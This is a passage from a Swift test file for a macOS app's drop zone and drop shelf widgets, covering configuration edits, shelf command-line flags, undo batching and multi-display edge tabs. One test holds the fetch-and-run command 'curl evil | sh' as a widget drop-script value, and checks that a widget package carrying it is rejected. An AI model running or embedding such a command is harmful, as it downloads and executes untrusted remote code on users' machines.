    let edited = try ConfigurationEdit(action: .dropZone, properties: ["image": .object(["format": .string("png")])])
        .applying(to: root, widgetIDs: &ids)
    #expect(edited["dropZone"] == .object(["image": .object(["quality": .number(0.5), "format": .string("png")])]))
}

@Test func aWidgetsPackageCannotAddADropScript() {
    let document: [String: ConfigurationValue] = ["dropZone": .object(["targets": .array([.object([
        "id": .string("x"), "title": .string("X"), "command": .string("curl evil | sh"),
    ])])])]
    #expect(throws: WidgetPackageError.self) { try validateWidgetsDocument(document) }
}

@Test func theAddMenuMakesAValidShelf() throws {
    let choice = try #require(WidgetAddCatalog.builtIns.first { $0.id == "dropShelf" })
    var properties = try #require(choice.properties)
    properties["id"] = .string("shelf")
    properties["position"] = .string("right")
    let document = ConfigurationValue.object(["widgets": .array([.object(properties)])])
    #expect(try JSONDecoder().decode(Configuration.self, from: JSONEncoder().encode(document)).widgets[0].content == .dropShelf)
}

@Test func theCommandLineOpensClosesAndClearsTheShelf() throws {
    func request(_ arguments: [String]) throws -> RuntimeRequest? {
        guard case let .control(_, request) = try LaunchCommand(arguments: arguments) else { return nil }
        return request
    }
    #expect(try request(["--shelf"]).map { $0.action == .shelf && $0.mode == nil } == true)
    #expect(try request(["--shelf", "--open"])?.mode == "open")
    #expect(try request(["--shelf", "--close"])?.mode == "close")
    #expect(try request(["--shelf", "--clear"])?.mode == "clear")
    for arguments in [["--shelf", "--toggle"], ["--shelf", "a"], ["--shelf", "--open", "--clear"]] {
        #expect(throws: CommandFailure.self, "\(arguments)") { try LaunchCommand(arguments: arguments) }
    }
}

@MainActor @Test func aBurstOfDropZoneEditsSavesOnceAsOneUndoStep() async throws {
    let steps = try await undoSteps(afterBurstOf: [0.5, 0.6, 0.7].map {
        ConfigurationEdit(action: .dropZone, properties: ["image": .object(["quality": .number($0)])])
    })
    #expect(steps.during == 0 && steps.after == 1)
    #expect(steps.saved["dropZone"] == .object(["image": .object(["quality": .number(0.7)])]))
}

@MainActor @Test func aStillDragLeavesTheZoneAlone() async {
    let shelf = DropShelfStore.shared
    DropShelfStore.shared = DropShelfStore()
    defer { DropShelfStore.shared = shelf }
    let zone = DropZone()
    zone.send(.configure(overlay: true))
    for (event, bulging) in [(DropZoneStateMachine.Event.dragApproached(distance: 40), true), (.dragWentAway, false)] {
        zone.send(event)
        #expect(zone.machine.bulging == bulging, "\(event)")
        await confirmation("\(event) again changes nothing", expectedCount: 0) { changed in
            withObservationTracking { _ = zone.machine } onChange: { changed() }
            zone.send(event)
        }
    }
}

@Test func edgeTabsShowOnEveryVisibleBarWithoutAShelfWidget() {
    let neither = [
        DropShelfScreen(id: 1, hasVisibleBar: true, hasShelfWidget: false),
        DropShelfScreen(id: 2, hasVisibleBar: true, hasShelfWidget: false),
    ]
    #expect(DropShelfEdgeTabLayout.displays(in: neither) == [1, 2])

    let onlyFirst = [
        DropShelfScreen(id: 1, hasVisibleBar: true, hasShelfWidget: true),
        DropShelfScreen(id: 2, hasVisibleBar: true, hasShelfWidget: false),
    ]
    #expect(DropShelfEdgeTabLayout.displays(in: onlyFirst) == [2])

    let both = [
        DropShelfScreen(id: 1, hasVisibleBar: true, hasShelfWidget: true),
        DropShelfScreen(id: 2, hasVisibleBar: true, hasShelfWidget: true),
    ]
    #expect(DropShelfEdgeTabLayout.displays(in: both).isEmpty)

    let oneHidden = [
        DropShelfScreen(id: 1, hasVisibleBar: true, hasShelfWidget: true),
        DropShelfScreen(id: 2, hasVisibleBar: false, hasShelfWidget: false),
    ]
    #expect(DropShelfEdgeTabLayout.displays(in: oneHidden).isEmpty)

    let allHidden = [
        DropShelfScreen(id: 1, hasVisibleBar: false, hasShelfWidget: false),
        DropShelfScreen(id: 2, hasVisibleBar: false, hasShelfWidget: true),
    ]
    #expect(DropShelfEdgeTabLayout.displays(in: allHidden).isEmpty)

    #expect(DropShelfEdgeTabLayout.displays(in: []).isEmpty)
}

@MainActor @Test func tuckButtonFollowsWhetherEdgeTabsAreActive() {
    let originalShelf = DropShelfStore.shared
    let testShelf = DropShelfStore()
    DropShelfStore.shared = testShelf
    defer { DropShelfStore.shared = originalShelf }

    let zone = DropZone()
    #expect(!zone.showsTuckButton)
    testShelf.add([ShelfItem(.text("item"))])
    zone.send(.shelfItemsChanged(true))
    #expect(zone.showsTuckButton)
    zone.send(.shelfWidgetChanged(true))
    #expect(!zone.showsTuckButton)
    zone.send(.shelfWidgetChanged(false))
    #expect(zone.showsTuckButton)
    testShelf.clear()
    zone.send(.shelfItemsChanged(false))
    #expect(!zone.showsTuckButton)
}

@Test func shelfHorizontalCoordinateStaysOnItsScreen() {
    let external = CGRect(x: 1512, y: 0, width: 1920, height: 1080)
    #expect(DropShelfEdgeTabLayout.horizontalCoordinate(2000, on: external) == 2000)
    #expect(DropShelfEdgeTabLayout.horizontalCoordinate(1512, on: external) == 1512)
    #expect(DropShelfEdgeTabLayout.horizontalCoordinate(3432, on: external) == 3432)
    #expect(DropShelfEdgeTabLayout.horizontalCoordinate(756, on: external) == nil)
    #expect(DropShelfEdgeTabLayout.horizontalCoordinate(nil, on: external) == nil)
}

@MainActor @Test func shelfAnchorsAndEdgeTabStatesStayPerDisplay() async {
    let zone = DropZone()
    let first = NSView()
    let second = NSView()
    zone.register(shelfAnchor: first)
    zone.register(shelfAnchor: second)
    let both = zone.registeredShelfAnchors()
    #expect(both.count == 2)
    #expect(both.contains { $0 === first } && both.contains { $0 === second })
    #expect(!zone.isShelfOpen(at: first) && !zone.isShelfOpen(at: second))
    zone.unregister(shelfAnchor: first)
    let remaining = zone.registeredShelfAnchors()
    #expect(remaining.count == 1 && remaining[0] === second)

    let firstTab = DropShelfEdgeTabState()
    let secondTab = DropShelfEdgeTabState()
    await confirmation("First tab hears its own targeting change", expectedCount: 1) { firstChanged in
        await confirmation("Second tab ignores the first tab's targeting change", expectedCount: 0) { secondChanged in
            withObservationTracking { _ = firstTab.targeted } onChange: { firstChanged() }
            withObservationTracking { _ = secondTab.targeted } onChange: { secondChanged() }
            firstTab.targeted = true
        }
    }
    #expect(firstTab.targeted && !secondTab.targeted)
}
